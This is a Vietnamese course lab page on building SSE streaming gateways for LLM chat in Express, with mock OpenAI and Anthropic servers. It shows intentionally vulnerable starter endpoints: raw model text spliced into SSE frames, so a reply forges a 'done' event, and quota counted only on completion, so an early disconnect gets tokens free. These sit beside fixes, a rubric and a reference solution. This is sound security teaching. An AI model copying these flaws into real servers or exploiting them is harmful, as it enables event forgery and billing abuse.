app.post('/api/chat/raw-sse', async (req, res) =&gt; {
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.flushHeaders();
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: req.body.message }],
  });
  let raw = '';
  for await (const c of st) raw += c.choices[0]?.delta?.content ?? '';
  // LOI: noi chuoi chua &#92;n&#92;n truc tiep vao khung data:
  res.write(&#96;event: delta&#92;ndata: &#36;{raw}&#92;n&#92;n&#96;);
  res.write('event: done&#92;ndata: {"forged":false}&#92;n&#92;n');
  res.end();
});

// BUG 4a (Bai 3.4): Gan req.on('close') sau express.json() =&gt; no ngay tren POST khoe manh!
let reqCloseFiredOnHealthyPost = false;
app.post('/api/chat/req-close-trap', async (_req, res) =&gt; {
  _req.on('close', () =&gt; {
    if (!res.writableEnded) reqCloseFiredOnHealthyPost = true;
  });
  await new Promise((r) =&gt; setTimeout(r, 30));
  res.json({ ok: true });
});

// BUG 4b &amp; BUG 5 (Bai 3.4 &amp; 3.1): Khong noi res.on('close') sang AbortController + chi ghi quota o done!
let naiveBackendChunks = 0;
let naiveQuotaRecorded = 0;
app.post('/api/chat/zombie-and-free-quota', async (req, res) =&gt; {
  res.setHeader('content-type', 'text/event-stream; charset=utf-8');
  res.flushHeaders();
  const st = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: req.body.message }],
  });
  let totalTokens = 0;
  for await (const c of st) {
    if (c.usage) totalTokens = c.usage.total_tokens;
    const d = c.choices[0]?.delta?.content ?? '';
    if (d) {
      naiveBackendChunks++;
      if (!res.writableEnded) res.write(&#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text: d })}&#92;n&#92;n&#96;);
    }
  }
  // LOI: neu client ngat som ma code chi tinh quota sau khi xong, so van = 0
  if (!res.destroyed) {
    naiveQuotaRecorded += totalTokens;
    res.write('event: done&#92;ndata: {}&#92;n&#92;n');
    res.end();
  }
});

const api = await new Promise((resolve) =&gt; {
  const s = app.listen(18921, '127.0.0.1', () =&gt; resolve(s));
});

try {
  // Chay Bug 1: Do Spread% cua endpoint gom buffer
  const t0 = performance.now();
  const r1 = await fetch('http://127.0.0.1:18921/api/chat/buffered', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'tieng-viet' }),
  });
  let firstMs = null;
  let lastMs = null;
  for await (const _chunk of r1.body) {
    const now = performance.now() - t0;
    if (firstMs === null) firstMs = now;
    lastMs = now;
  }
  const spreadPct = lastMs &gt; 0 ? Math.round(((lastMs - firstMs) / lastMs) * 100) : 0;
  console.log(
    &#96;[Bug 1 - Buffered dump] firstMs=&#36;{Math.round(firstMs)}ms | totalMs=&#36;{Math.round(lastMs)}ms | spread=&#36;{spreadPct}% | verdict=BUFFERED_DUMP&#96;
  );

  // Chay Bug 2: Cat goi 7 byte tren luong SSE tieng Viet + parser ngay tho khong TextDecoder({stream:true})
  const rawRes = await fetch(&#96;&#36;{srv.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'tieng-viet' }] }),
  });
  const fullBuf = Buffer.from(await rawRes.arrayBuffer());
  let naiveParseErrors = 0;
  let corruptedUtf8 = 0;
  let naiveText = '';
  for (let i = 0; i &lt; fullBuf.length; i += 7) {
    const piece = fullBuf.subarray(i, i + 7).toString('utf8'); // LOI: khong co state UTF-8 + khong buffer dong
    if (piece.includes('&#92;uFFFD')) corruptedUtf8++;
    for (const block of piece.split('&#92;n&#92;n')) {
      const dataLine = block.split('&#92;n').find((l) =&gt; l.startsWith('data: '));
      if (!dataLine) continue;
      const payload = dataLine.slice(6).trim();
      if (payload === '[DONE]') continue;
      try {
        naiveText += JSON.parse(payload).choices?.[0]?.delta?.content ?? '';
      } catch {
        naiveParseErrors++;
      }
    }
  }
  console.log(
    &#96;[Bug 2 - Naive 7B SSE parser] corruptedUtf8Chunks=&#36;{corruptedUtf8} | jsonParseErrors=&#36;{naiveParseErrors} | recoveredChars=&#36;{naiveText.length}&#96;
  );

  // Chay Bug 3: Kiem tra SSE Frame Injection
  const r3 = await fetch('http://127.0.0.1:18921/api/chat/raw-sse', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'tiem-sse' }),
  });
  const sseBody = await r3.text();
  const parsedEvents = sseBody
    .trim()
    .split('&#92;n&#92;n')
    .map((b) =&gt; {
      const ev = b.match(/^event:&#92;s*(.+)$/m)?.[1] ?? 'message';
      const dt = b.match(/^data:&#92;s*(.+)$/m)?.[1] ?? '';
      return { ev, dt };
    });
  const forged = parsedEvents.find((e) =&gt; e.ev === 'done' &amp;&amp; e.dt.includes('"forged":true'));
  console.log(
    &#96;[Bug 3 - SSE Frame Injection] totalEvents=&#36;{parsedEvents.length} | forgedDoneInjected=&#36;{Boolean(forged)} | payload=&#36;{forged?.dt}&#96;
  );

  // Chay Bug 4a: req.on('close') no tren POST khoe manh
  await fetch('http://127.0.0.1:18921/api/chat/req-close-trap', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'ping' }),
  });
  console.log(&#96;[Bug 4a - req.on('close') trap] firedOnHealthyPost=&#36;{reqCloseFiredOnHealthyPost}&#96;);

  // Chay Bug 4b &amp; Bug 5: Client huy sau 5 chunk =&gt; backend van chay het 40 chunk (zombie) &amp; quota = 0
  const clientAc = new AbortController();
  const r4 = await fetch('http://127.0.0.1:18921/api/chat/zombie-and-free-quota', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ message: 'dai' }),
    signal: clientAc.signal,
  });
  const reader = r4.body.getReader();
  const dec = new TextDecoder();
  let clientDeltas = 0;
  let buf = '';
  try {
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      buf += dec.decode(value, { stream: true });
      while (buf.includes('&#92;n&#92;n')) {
        const idx = buf.indexOf('&#92;n&#92;n');
        const frame = buf.slice(0, idx);
        buf = buf.slice(idx + 2);
        if (frame.includes('event: delta')) {
          clientDeltas++;
          if (clientDeltas === 5) clientAc.abort();
        }
      }
    }
  } catch {
    // AbortError phia client
  } finally {
    reader.releaseLock();
  }
  // Cho zombie stream chay xong de do thiet hai
  await new Promise((r) =&gt; setTimeout(r, 650));
  const lastLlmLog = srv.nhatKy.at(-1);
  console.log(
    &#96;[Bug 4b &amp; 5 - Zombie stream + quota bypass] clientDeltas=&#36;{clientDeltas} | backendReadChunks=&#36;{naiveBackendChunks} | llmAborted=&#36;{lastLlmLog.huy} | quotaRecorded=&#36;{naiveQuotaRecorded}&#96;
  );
} finally {
  await new Promise((r) =&gt; {
    api.closeAllConnections?.();
    api.close(r);
  });
  await srv.dong();
}</code></pre>

<p>Chạy <code>node chay/llm-3-5-lab/01-starter-hong.mjs</code>. Output đo thật một lần chạy trên máy soạn (macOS arm64, Node v26.8.1, máy chủ giả cục bộ — số mili-giây trên máy bạn sẽ khác):</p>
<div class="out">[Bug 1 - Buffered dump] firstMs=224ms | totalMs=224ms | spread=0% | verdict=BUFFERED_DUMP
[Bug 2 - Naive 7B SSE parser] corruptedUtf8Chunks=4 | jsonParseErrors=6 | recoveredChars=0
[Bug 3 - SSE Frame Injection] totalEvents=4 | forgedDoneInjected=true | payload={"forged":true,"role":"admin"}
[Bug 4a - req.on('close') trap] firedOnHealthyPost=true
[Bug 4b &amp; 5 - Zombie stream + quota bypass] clientDeltas=5 | backendReadChunks=40 | llmAborted=false | quotaRecorded=0</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tin header <code>Content-Type: text/event-stream</code> và gắn <code>req.on('close')</code> trên route POST.</strong> Hãy nhìn kỹ Bug 1 và Bug 4a ở trên. Ở Bug 1, response mang đúng header <code>text/event-stream</code> nhưng <code>spread=0%</code> vì route đã gom hết các mẩu vào biến chuỗi rồi mới <code>res.end()</code>. Ở Bug 4a, vì <code>express.json()</code> đã đọc xong phần body request nên <code>req.on('close')</code> nổ ngay trên một yêu cầu POST hoàn toàn khoẻ mạnh (<code>firedOnHealthyPost=true</code>)! Luôn đo <code>Spread%</code> để kiểm chứng stream chảy thật, và luôn dùng <code>res.on('close')</code> kèm <code>!res.writableEnded</code> để bắt đúng lúc client rời đi giữa chừng.</p></div>

<h3>💡 Gợi ý theo 3 bậc — mở từng tầng một</h3>
<p>Hãy tự tay viết bản sửa trước. Chỉ đọc xuống tầng tiếp theo khi bạn thật sự kẹt:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Gợi ý bậc 1 — Kiến trúc</span><span class="lz-v">Tách Sprint 3 gọn thành hai tệp chạy độc lập: (1) Cổng Streaming Express 5 (<code>02-giai-labflow-sprint3.mjs</code>) gói app vào factory <code>createLabFlowApp({ oa, an, config, testHarnessHook })</code> để <code>AssistBodySchema</code> production hoàn toàn không chứa cờ test, kiểm hạn mức ngày cho cả <code>classify_sync</code> (có bọc <code>try/catch</code> trả HTTP 502 khi JSON hỏng) lẫn <code>chat_stream</code>, kèm <code>StreamAdmissionGuard</code>, <code>writeSseWithTimeout()</code> và 8 ca kiểm chứng tự động; và (2) Bộ Kiểm Toán Luồng chạy kiểu CI (<code>03-giai-stream-audit-suite.mjs</code>) kiểm <code>createSseFrameParser()</code>, <code>runStreamAccumulator()</code>, đo proxy mô phỏng gom đệm và chốt chống đua <code>turnId</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Gợi ý bậc 2 — Lỗi trước header, đánh đổi heartbeat &amp; khác biệt huỷ 2 SDK</span><span class="lz-v">Mở kết nối tới nhà cung cấp LLM <em>trước khi</em> gọi <code>res.flushHeaders()</code> (<code>await oa.chat.completions.create(..., { signal })</code> / <code>await an.messages.stream(..., { signal }).withResponse()</code>) giúp lỗi <code>429</code> từ upstream ném ngoại lệ trước khi header HTTP 200 SSE được đẩy đi, trả JSON HTTP <code>429</code> + <code>Retry-After</code> sạch sẽ. Nắm rõ đánh đổi: <code>: ping</code> chỉ bắt đầu <em>sau</em> khi upstream trả header, nên không che được khoảng im &gt;100 giây trước header (muốn che pha đó phải xả header + bật <code>: ping</code> trước và đổi lỗi <code>429</code> thành <code>event: error</code> trong SSE). Giữ nhịp tim chạy theo độ im lặng (chỉ ghi <code>: ping&#92;n&#92;n</code> khi <code>Date.now() - lastWriteAt &gt;= heartbeatMs</code>) tới tận <code>finally</code> để che cả pha chờ sau header lẫn khoảng im giữa luồng (thinking / tool). Nhớ khác biệt SDK ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>: OpenAI thoát êm khi abort, còn Anthropic ném <code>Anthropic.APIUserAbortError</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Gợi ý bậc 3 — Danh sách kiểm gần lời giải cho hạch toán &amp; parser</span><span class="lz-v">Trong <code>finally</code>, luôn ghi sổ token khi <code>upstreamStarted === true</code>: <code>const billedIn = knownInputTokens || estTokens(message); const billedOut = finalOutputTokens || (streamedText.length &gt; 0 ? estTokens(streamedText) : 0);</code>. Luôn mã hoá mọi payload SSE bằng <code>JSON.stringify(dataObj)</code> để các chuỗi <code>&#92;n&#92;n</code> nằm trong câu trả lời biến thành <code>&#92;&#92;n&#92;&#92;n</code> vô hại. Trong <code>createSseFrameParser()</code>, giữ đúng một đối tượng <code>new TextDecoder('utf-8')</code> xuyên suốt luồng bằng <code>dec.decode(chunkBytes, { stream: true })</code>, chuẩn hoá <code>&#92;r&#92;n</code> → <code>&#92;n</code>, tách khung theo <code>&#92;n&#92;n</code>, bỏ qua dòng bắt đầu bằng <code>:</code> và giới hạn <code>maxBufferBytes</code>.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Chỉ cộng sổ hạn mức ở <code>done</code> và quên mất OpenAI thoát <code>for await</code> êm ru khi bị abort.</strong> Nhìn vào Bug 4b &amp; 5: nếu chỉ ghi nhận token khi phát sự kiện <code>done</code>, kẻ tấn công chỉ cần huỷ kết nối ngay trước <code>done</code> là lấy được token miễn phí vô tận (<code>quotaRecorded=0</code>). Đồng thời, khi bạn truyền <code>AbortSignal.timeout()</code> vào <code>openai 5.23.2</code>, bộ lặp stream của SDK tự bắt <code>AbortError</code> và thoát êm không ném ngoại lệ — nên nếu bạn chỉ gửi <code>event: error</code> trong nhánh <code>catch</code>, các lượt bị timeout bên OpenAI sẽ im lặng rơi sang lỗi đứt luồng chung thay vì báo đúng mã <code>STREAM_TIMEOUT</code>.</p></div>

<h3>📊 Thang chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Tự chấm nghiêm túc bài làm của mình theo đúng phong cách đề thi thực hành PE ở trường:</p>
<table>
  <thead>
    <tr><th>Tiêu chí</th><th>Bộ kiểm xác minh điều gì</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td>1. Định tuyến 3 làn, Cửa strict &amp; An toàn sync (3.1, 3.3)</td><td><code>classify_sync</code> chạy JSON không stream (<code>stream=false</code>), cộng sổ hạn mức và trả HTTP <code>502:INVALID_MODEL_OUTPUT</code> khi JSON hỏng; <code>nightly_digest</code> trả HTTP 503 khi mặc định tắt; Zod <code>.strict()</code> thuần production (không có cờ test) chặn trường lạ (<code>bypassQuota</code>, <code>simulate429</code>) bằng HTTP 400 với <code>0</code> lượt gọi LLM.</td><td>2.0</td></tr>
    <tr><td>2. Relay SSE chuẩn hoá 2 SDK &amp; Heartbeat (3.2, 3.3)</td><td>Cả OpenAI lẫn Anthropic đều trả chung bộ sự kiện JSON <code>meta</code>/<code>delta</code>/<code>done</code> có usage; lỗi upstream <code>429</code> trước <code>headersSent</code> trả HTTP 429 JSON + <code>Retry-After</code>; khoảng chờ sau header phát nhịp tim <code>: ping</code> theo độ im lặng; chuỗi chứa <code>&#92;n&#92;nevent: done</code> ra <code>forgedDone=false</code>.</td><td>2.0</td></tr>
    <tr><td>3. Huỷ xuyên suốt &amp; Chốt chống chạy tràn (3.3, 3.4)</td><td><code>res.on('close')</code> + <code>AbortSignal.any()</code> huỷ được cả OpenAI lẫn Anthropic ở upstream (<code>llmAborted=true</code>), giữ nguyên phần chữ đã nhận ở trạng thái <code>stopped</code> với <code>uiError=null</code>; hard timeout trả <code>STREAM_TIMEOUT</code>; <code>maxChars</code> trả <code>MAX_CHARS_EXCEEDED</code>.</td><td>2.0</td></tr>
    <tr><td>4. Gác cửa đồng thời &amp; Sổ hạn mức trong <code>finally</code> (3.1, 3.4)</td><td>Luồng đồng thời thứ 2 của cùng sinh viên bị chặn HTTP <code>429 TOO_MANY_USER_STREAMS</code>; huỷ giữa chừng lặp lại vẫn cộng dồn sổ trong <code>finally</code> và bị chặn HTTP <code>429 DAILY_QUOTA_EXCEEDED</code>; sau khi chạy xong <code>activeStreams=0</code> và <code>activeHeartbeats=0</code>.</td><td>2.0</td></tr>
    <tr><td>5. Bộ Kiểm Toán Luồng 4 phép kiểm (3.1–3.4)</td><td>Parser vượt qua cắt gói 7 byte và 1 byte trên tiếng Việt UTF-8 (<code>exact=true</code>, <code>err=0</code>); <code>StreamAccumulator</code> phân loại đúng 4 trạng thái và chỉ lưu <code>COMPLETED</code>; <code>Spread%</code> bắt đúng tuyến proxy mô phỏng bật/tắt đệm; <code>turnId</code> chặn rò chữ Lượt 1; tổng kết <code>4/4 [PASS]</code>.</td><td>2.0</td></tr>
  </tbody>
</table>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Đối chiếu bài làm của bạn với hai script tham khảo dưới đây. Đừng chép mù — hãy đọc kỹ <em>vì sao từng chốt kiểm nằm đúng tầng đó</em> để ghép liền mạch bốn bài học của Chương 3 thành một kiến trúc thống nhất.</p>

<h4>Phần 1: Cổng Streaming SSE LabFlow Sprint 3 trên Express 5</h4>
<pre><code class="language-javascript">// chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs
// LOI GIAI THAM KHAO PHAN 1: Cong Streaming SSE LabFlow Sprint 3 tren Express 5
// Gop tron Chuong 3: 3-lane router + Zod .strict() (khong co co test) + Daily Quota cho ca 2 lan goi LLM
// + StreamAdmissionGuard + SSE Relay chuan hoa 2 SDK (OpenAI &amp; Anthropic) khong buffer
// + Heartbeat : ping theo do im lang (idle-aware) + chong SSE Frame Injection
// + writeSseWithTimeout + maxChars guard + huy xuyen suot (res.on('close') + AbortSignal.any).
import http from 'node:http';
import express from 'express';
import { z } from 'zod';
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 18000);
safetyTimer.unref();

const estTokens = (s) =&gt; Math.max(1, Math.ceil(String(s ?? '').length / 4));
const longReply = Array.from({ length: 40 }, (_, i) =&gt; &#96;bước_&#36;{i + 1}&#96;).join(' ');
const runawayReply = 'Cảnh báo mô phỏng model phớt lờ max_tokens: ' + 'token '.repeat(50);

// May chu LLM gia chinh (OpenAI + Anthropic thuong)
const srvFast = await batLlmGia({
  port: 18922,
  kichBan: {
    treDauMs: 35,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('phan-loai-hong')) return '{"intent":"DAT_PHONG"'; // JSON bi cat cut / hong
      if (u.includes('phan-loai')) return '{"intent":"DAT_PHONG","room":"B201"}';
      if (u.includes('tiem-sse')) return 'Phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true}&#92;n&#92;nMời đặt.';
      if (u.includes('vuot-maxchars')) return runawayReply;
      if (u.includes('dai')) return longReply;
      return 'Phòng B201 mở cửa từ 07:00 đến 21:00, sinh viên cần đặt trước 2 tiếng.';
    },
  },
});

// May chu Anthropic gia mo phong khoang im SAU khi da tra HTTP 200 + message_start (nghi 230ms truoc text_delta)
// Luu y: day la khoang im SAU header; neu upstream im &gt;~100s TRUOC khi tra header, xem danh doi o phan giang!
const srvSlowPrefill = http.createServer(async (req, res) =&gt; {
  for await (const _ of req) { /* doc het body */ }
  res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8', 'cache-control': 'no-cache' });
  res.flushHeaders();
  const send = (ev, obj) =&gt; res.write(&#96;event: &#36;{ev}&#92;ndata: &#36;{JSON.stringify(obj)}&#92;n&#92;n&#96;);
  send('message_start', {
    type: 'message_start',
    message: { id: 'msg_slow_1', type: 'message', role: 'assistant', model: 'MODEL_TOT', content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 14, output_tokens: 1 } },
  });
  await new Promise((r) =&gt; setTimeout(r, 230));
  if (res.destroyed) return;
  send('content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } });
  const words = 'Đã kiểm tra quy định mượn máy chiếu phòng C302: tối đa 3 tiếng mỗi ca.'.match(/&#92;S+&#92;s*/g) ?? [];
  for (const w of words) {
    if (res.destroyed) return;
    send('content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: w } });
    await new Promise((r) =&gt; setTimeout(r, 12));
  }
  send('content_block_stop', { type: 'content_block_stop', index: 0 });
  send('message_delta', { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 19 } });
  send('message_stop', { type: 'message_stop' });
  res.end();
});
await new Promise((r) =&gt; srvSlowPrefill.listen(18924, '127.0.0.1', r));

const oa = new OpenAI({ baseURL: srvFast.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const anFast = new Anthropic({ baseURL: srvFast.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });
const anSlow = new Anthropic({ baseURL: 'http://127.0.0.1:18924', apiKey: 'sk-demo', maxRetries: 0 });

// --- Tang 1: Cau hinh &amp; Cua Zod .strict() (THUAN PRODUCTION — KHONG chua co kiem thu!) ---
const CONFIG = {
  enableBackgroundAi: false, // Mac dinh TAT (bai hoc cuongthai.com)
  maxStreamsPerUser: 1,
  maxGlobalStreams: 3,
  dailyTokenCap: 100,
  heartbeatMs: 70,
  hardTimeoutMs: 900,
  maxChars: 140,
  slowWriteTimeoutMs: 250,
};

// Tuyet doi KHONG dat simulate429 / slowPrefill / customHardTimeoutMs vao schema production!
// Moi co mo phong loi phai nam o phia test harness (hoac chi bat khi NODE_ENV === 'test').
const AssistBodySchema = z
  .object({
    studentId: z.string().min(3).max(32),
    mode: z.enum(['chat_stream', 'classify_sync', 'nightly_digest']),
    provider: z.enum(['openai', 'anthropic']).default('openai'),
    message: z.string().min(1).max(2000),
  })
  .strict();

// --- Tang 2: StreamAdmissionGuard &amp; So han muc ngay ---
class StreamAdmissionGuard {
  constructor(maxPerUser, maxGlobal) {
    this.maxPerUser = maxPerUser;
    this.maxGlobal = maxGlobal;
    this.activeGlobal = 0;
    this.byUser = new Map();
  }
  acquire(userId) {
    const u = this.byUser.get(userId) ?? 0;
    if (u &gt;= this.maxPerUser) return { ok: false, status: 429, code: 'TOO_MANY_USER_STREAMS' };
    if (this.activeGlobal &gt;= this.maxGlobal) return { ok: false, status: 503, code: 'SERVER_STREAM_CAPACITY_FULL' };
    this.byUser.set(userId, u + 1);
    this.activeGlobal++;
    return { ok: true };
  }
  release(userId) {
    const u = (this.byUser.get(userId) ?? 1) - 1;
    if (u &lt;= 0) this.byUser.delete(userId);
    else this.byUser.set(userId, u);
    this.activeGlobal = Math.max(0, this.activeGlobal - 1);
  }
}

// --- Tang 3: Ham ghi SSE an toan (chan tiem khung SSE + backpressure timeout) ---
function writeSseWithTimeout(res, event, dataObj, timeoutMs) {
  if (res.writableEnded || res.destroyed) return Promise.resolve(false);
  // JSON.stringify bien moi &#92;n thanh &#92;&#92;n =&gt; chan tiem khung SSE (khong thay the loc XSS phia client)
  const frame = event
    ? &#96;event: &#36;{event}&#92;ndata: &#36;{JSON.stringify(dataObj)}&#92;n&#92;n&#96;
    : &#96;: &#36;{String(dataObj).replace(/[&#92;r&#92;n]+/g, ' ')}&#92;n&#92;n&#96;;
  if (res.write(frame)) return Promise.resolve(true);
  return new Promise((resolve) =&gt; {
    let settled = false;
    const done = (ok) =&gt; {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      res.off('drain', onDrain);
      res.off('close', onClose);
      resolve(ok);
    };
    const onDrain = () =&gt; done(true);
    const onClose = () =&gt; done(false);
    const timer = setTimeout(() =&gt; done(false), timeoutMs);
    res.once('drain', onDrain);
    res.once('close', onClose);
  });
}

// Dong goi Express app thanh factory: production goi createLabFlowApp({ oa, an: anFast, config: CONFIG })
// ma KHONG truyen testHarnessHook =&gt; khong bao gio gui header gia loi hay doi timeout tu ben ngoai.
function createLabFlowApp({ oa: oaClient, an: anClient, config, testHarnessHook = null }) {
  const guard = new StreamAdmissionGuard(config.maxStreamsPerUser, config.maxGlobalStreams);
  const dailyQuotaUsed = new Map();
  let activeHeartbeats = 0;
  const shutdownAbort = new AbortController();

  const app = express();
  app.use(express.json());

  app.post('/api/labflow/assist', async (req, res) =&gt; {
    const parsed = AssistBodySchema.safeParse(req.body);
    if (!parsed.success) {
      return res.status(400).json({
        error: { code: 'INVALID_REQUEST', issue: parsed.error.issues[0]?.code ?? 'invalid' },
      });
    }
    const { studentId, mode, provider, message } = parsed.data;
    // Hook test chi ton tai khi test harness chu dong tiem vao (hoac NODE_ENV === 'test'); production = {}
    const hook = testHarnessHook ? testHarnessHook() ?? {} : {};

    // Lan 3: Job chay nen mac dinh TAT (0 luot goi LLM)
    if (mode === 'nightly_digest') {
      if (!config.enableBackgroundAi) {
        return res.status(503).json({ error: { code: 'BACKGROUND_AI_DISABLED' } });
      }
    }

    // Kiem han muc ngay TRUOC cho CA HAI lan co goi LLM (classify_sync &amp; chat_stream)
    const usedBefore = dailyQuotaUsed.get(studentId) ?? 0;
    if (usedBefore &gt;= config.dailyTokenCap) {
      return res.status(429).json({
        error: { code: 'DAILY_QUOTA_EXCEEDED', used: usedBefore, cap: config.dailyTokenCap },
      });
    }

    // Lan 2: Phan loai nhanh cho may doc — KHONG stream, van ghi so token &amp; boc try/catch JSON.parse
    if (mode === 'classify_sync') {
      try {
        const r = await oaClient.chat.completions.create({
          model: 'MODEL_RE',
          stream: false,
          messages: [{ role: 'user', content: message }],
        });
        const raw = r.choices[0]?.message?.content ?? '';
        const syncTokens = r.usage?.total_tokens ?? estTokens(message) + estTokens(raw);
        dailyQuotaUsed.set(studentId, (dailyQuotaUsed.get(studentId) ?? 0) + syncTokens);
        let parsedJson;
        try {
          parsedJson = JSON.parse(raw);
        } catch {
          // JSON hong tu model: tra 502 thay vi 500; se giai quyet triet de bang JSON Schema o Chuong 4
          return res.status(502).json({ error: { code: 'INVALID_MODEL_OUTPUT' } });
        }
        return res.json({
          mode: 'classify_sync',
          model: 'MODEL_RE',
          stream: false,
          result: parsedJson,
          usage: r.usage,
        });
      } catch (err) {
        const status = err?.status ?? 502;
        return res.status(status).json({ error: { code: 'UPSTREAM_ERROR', status } });
      }
    }

    // Lan 1: Chat streaming SSE — xin suat dong thoi o StreamAdmissionGuard TRUOC headersSent
    const slot = guard.acquire(studentId);
    if (!slot.ok) return res.status(slot.status).json({ error: { code: slot.code } });

    // Tang 4: Noi res.on('close') (KHONG dung req.on('close')!) + AbortSignal.any
    const clientAbort = new AbortController();
    const guardAbort = new AbortController();
    const hardTimeoutMs = hook.hardTimeoutMs ?? config.hardTimeoutMs;
    const timeoutSignal = AbortSignal.timeout(hardTimeoutMs);
    const upstreamSignal = AbortSignal.any([
      clientAbort.signal,
      guardAbort.signal,
      timeoutSignal,
      shutdownAbort.signal,
    ]);

    let clientDisconnected = false;
    res.on('close', () =&gt; {
      if (!res.writableEnded) {
        clientDisconnected = true;
        clientAbort.abort('CLIENT_DISCONNECTED');
      }
    });

    let heartbeatTimer = null;
    let lastWriteAt = Date.now();
    let knownInputTokens = 0;
    let finalOutputTokens = 0;
    let streamedText = '';
    let finishReason = null;
    let sawTerminal = false;
    let abortReason = null;
    let upstreamStarted = false;

    const stopHeartbeat = () =&gt; {
      if (heartbeatTimer) {
        clearInterval(heartbeatTimer);
        heartbeatTimer = null;
        activeHeartbeats--;
      }
    };

    try {
      // Danh doi: mo ket noi upstream TRUOC khi flush HTTP 200 SSE de loi 429/401 tra HTTP JSON + Retry-After sach.
      // Gioi han: : ping chi bat dau SAU khi upstream tra HTTP header; neu upstream im &gt;125s truoc header,
      // Cloudflare van cat 524 (muon che ca pha truoc header phai flush header + ping truoc va doi 429 thanh event: error).
      const extraHeaders = hook.extraHeaders ?? {};
      let oaStream = null;
      let anStream = null;
      if (provider === 'openai') {
        oaStream = await oaClient.chat.completions.create(
          {
            model: 'MODEL_TOT',
            stream: true,
            stream_options: { include_usage: true },
            messages: [{ role: 'user', content: message }],
          },
          { signal: upstreamSignal, headers: extraHeaders }
        );
        upstreamStarted = true;
      } else {
        const client = hook.anthropicClient ?? anClient;
        const s = client.messages.stream(
          { model: 'MODEL_TOT', max_tokens: 300, messages: [{ role: 'user', content: message }] },
          { signal: upstreamSignal, headers: extraHeaders }
        );
        await s.withResponse();
        anStream = s;
        upstreamStarted = true;
      }

      if (clientDisconnected) return;

      // Da nhan HTTP 200 tu upstream =&gt; bat SSE ngay khong buffer
      res.setHeader('content-type', 'text/event-stream; charset=utf-8');
      res.setHeader('cache-control', 'no-cache, no-transform');
      res.setHeader('connection', 'keep-alive');
      res.setHeader('x-accel-buffering', 'no');
      res.flushHeaders();

      await writeSseWithTimeout(res, 'meta', { provider, model: 'MODEL_TOT', mode }, config.slowWriteTimeoutMs);
      lastWriteAt = Date.now();

      // Heartbeat theo do im lang (idle-aware): chay suot vong doi stream cho toi finally
      // =&gt; che duoc ca khoang cho sau header lan khoang im giua luong (thinking / tool), khong spam khi chu dang chay
      activeHeartbeats++;
      heartbeatTimer = setInterval(() =&gt; {
        if (!res.writableEnded &amp;&amp; !res.destroyed &amp;&amp; Date.now() - lastWriteAt &gt;= config.heartbeatMs) {
          res.write(': ping&#92;n&#92;n');
          lastWriteAt = Date.now();
        }
      }, config.heartbeatMs);

      const pushDelta = async (delta) =&gt; {
        if (!delta) return true;
        if (streamedText.length + delta.length &gt; config.maxChars) {
          abortReason = 'MAX_CHARS_EXCEEDED';
          guardAbort.abort(abortReason);
          return false;
        }
        streamedText += delta;
        const ok = await writeSseWithTimeout(res, 'delta', { text: delta }, config.slowWriteTimeoutMs);
        lastWriteAt = Date.now();
        if (!ok) {
          abortReason = 'SLOW_CLIENT_TIMEOUT';
          guardAbort.abort(abortReason);
          return false;
        }
        return true;
      };

      if (oaStream) {
        for await (const chunk of oaStream) {
          if (chunk.usage) {
            knownInputTokens = chunk.usage.prompt_tokens;
            finalOutputTokens = chunk.usage.completion_tokens;
          }
          const ch = chunk.choices[0];
          if (ch?.delta?.content) {
            if (!(await pushDelta(ch.delta.content))) break;
          }
          if (ch?.finish_reason) {
            finishReason = ch.finish_reason;
            sawTerminal = true;
          }
        }
      } else if (anStream) {
        for await (const ev of anStream) {
          if (ev.type === 'message_start') {
            knownInputTokens = ev.message?.usage?.input_tokens ?? 0;
          } else if (ev.type === 'content_block_delta' &amp;&amp; ev.delta?.type === 'text_delta') {
            if (!(await pushDelta(ev.delta.text))) break;
          } else if (ev.type === 'message_delta') {
            finishReason = ev.delta?.stop_reason ?? null;
            finalOutputTokens = ev.usage?.output_tokens ?? 0;
          } else if (ev.type === 'message_stop') {
            sawTerminal = true;
          }
        }
      }

      // Phan loai ly do thoat (OpenAI thoat em khong nem loi khi abort!)
      if (!abortReason &amp;&amp; timeoutSignal.aborted) abortReason = 'STREAM_TIMEOUT';
